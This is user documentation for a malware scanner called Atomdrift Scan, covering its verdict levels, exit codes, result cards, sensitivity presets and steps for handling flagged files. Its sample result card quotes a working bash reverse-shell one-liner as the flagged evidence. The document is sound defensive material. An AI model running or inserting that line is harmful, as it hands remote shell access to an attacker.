# Understanding results

Atomdrift Scan never asks you to take its word for a verdict: every flagged
file comes with the lines of code that earned it.

## Verdicts

| Verdict | What it means | Exit code |
| --- | --- | --- |
| **Benign** | Nothing crossed the threshold. That is [not proof the file is safe](how-it-works.md#limits). | `0` |
| **Suspicious** | The file fires at a looser level than yours, or the rules found severe behavior the model did not flag. Have a person look. | `2` |
| **Hostile** | The file fires at your false-positive level, or matches a known-bad file. | `1` |
| **Dual-use** | A reviewer ruled these exact bytes legitimate, but capable of misuse. | `2` |

The most severe verdict wins: one hostile file in a tree exits `1` no matter
what else is in it.

## Reading a card

Every flagged file gets a card:

```text
  ●  test.sh
     Hostile 91% · Bash interactive reverse shell with stdin redirection
     c58733f3af55494ea3c4be25510ec303e38e9cae25180ac8252665f9395080f0 · 40 B

        1 │ bash -i >& /dev/tcp/192.0.2.1/4444 0>&1
          ╰ Bash interactive reverse shell with stdin redirection
```

Read it top-down:

1. **What the file is**: its path, and its type when atomscan knows it.
2. **What it is judged to be**: the verdict, a percentage, and one sentence
   saying why.
3. **The digest to search for**: the SHA-256, and the file's size.
4. **The proof**: the source lines that matched, each with the behavior a
   rule identified beneath it.

A dependency or archive member that contributed to the verdict gets a card of
its own, one level in.

### The percentage

The percentage shows how far the model leans toward hostile. It is scaled for
display, so don't treat it as a probability. For a calibrated number, read
`fires_at` in the [JSON output](JSON.md#fires_at).

A mark in place of the percentage means Atomdrift Uplink settled the verdict:

- `✓`: confirmed, or labelled by a reviewer
- `↑`: raised above the local verdict
- `↓`: lowered below the local verdict

[Privacy and network behavior](privacy.md#atomdrift-uplink) explains when
Uplink is asked, and how to turn it off.

## When a file is flagged

1. **Don't run it.**
2. **Read the evidence.** Each line names a file, a line number, and a
   behavior.
3. **Ask whether that behavior belongs.** A reverse shell has no business in
   a logging library. Raw sockets are what you expect from a network scanner.
4. **If it doesn't belong, remove it** and work out how it got there. Keep
   the SHA-256: it identifies the exact bytes to anyone you report it to.
5. **If it's a published package, tell the registry.**
6. **If atomscan got it wrong, tell us.** See
   [Fixing a wrong verdict](wrong-verdicts.md).

atomscan reports; it will not quarantine or delete anything.

## Accepting a known finding

atomscan has no allow-list, and no way to suppress a finding, yet. If it
flags something you have checked and trust:

- **report it**, so the rule gets fixed for everyone: see
  [Fixing a wrong verdict](wrong-verdicts.md)
- **gate on a stricter level**, such as `-0`, where fewer legitimate files
  fire
- **keep the exception in your pipeline**: `-f json` gives you the SHA-256
  and the decision for every file

## Tune the sensitivity

Use `-0` through `-9` to choose sensitivity relative to the model's
recommendation. Higher presets are looser.

- `-0` is the strictest preset.
- Omission and `-5` use the model's recommendation.
- `-9` is the loosest preset, up to the model's maximum.

Use `--fpr N` to pin an exact budget independent of the model's default.
These are calibration targets, not guarantees. See
[CI and automation](INTEGRATION.md#set-the-false-positive-level).

## Every element of the output

> **To be written**
>
> - An annotated screenshot labelling each part of a card, a nested
>   dependency card, the header line and the summary line.
> - The summary line counters (hostile, suspicious, known-bad, known-good).
> - What `--show` and `--mode` change about what is printed.
> - Color and symbol legend, and the `--light` and `--dark` themes.
> - `atomscan render`: printing a saved report again.

## Glossary

> **To be written**
>
> - Known-good, known-bad, sighted, conflicted, dual-use, labelled.
> - Finding, rule, trait, criticality (1 to 5).
> - How to read a finding ID such as
>   `objectives/command-and-control/reverse-shell/dev-tcp::dev-tcp-revshell`.
> - `intel/feed/…` and `intel/reference/…` findings.

## Worked examples

> **To be written**
>
> - One true positive for each common case: a malicious npm package, a
>   trojaned installer script, a packed Windows binary.
> - One legitimate tool that is flagged (a penetration-testing tool, a remote
>   administration tool), and the reasoning that clears or confirms it.
> - One file that is suspicious but not hostile, and how a reviewer decides.
> - For each: the command, the card, the decision, the action taken.

## Triage procedure

> **To be written**
>
> - A decision chart: flagged file, evidence, decision, action.
> - What to record for an incident: `atomscan version` output, the SHA-256,
>   the `json-full` report.
> - Who to notify: registry abuse contacts by ecosystem.
> - A tested recipe for keeping an exception list in a pipeline, until
>   atomscan can suppress a finding itself.
